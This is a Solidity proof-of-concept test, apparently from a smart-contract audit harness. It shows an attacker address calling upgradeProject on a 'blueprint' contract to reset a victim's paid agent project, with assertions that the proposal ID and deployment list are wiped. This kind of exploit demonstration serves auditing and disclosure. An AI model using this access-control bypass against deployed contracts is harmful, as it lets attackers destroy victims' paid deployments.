// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_348_L04_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xBAD);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _victimCreatesAgent(bytes32 pid) private returns (bytes32 reqId) {
        vm.prank(VICTIM);
        reqId = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://server",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        _setupPayment();

        bytes32 pid = keccak256("victim-project");
        _victimCreatesAgent(pid);

        (, , bytes32[] memory beforeList) = blueprint.getProjectInfo(pid);
        assertGt(beforeList.length, 0, "no deployment before attack");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("attackerResetsVictimProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 proposalId, bytes32[] memory afterList) = blueprint.getProjectInfo(pid);
        assertEq(proposalId, bytes32(0), "proposal not reset");
        assertEq(afterList.length, 0, "deployment list not reset");
    }
}
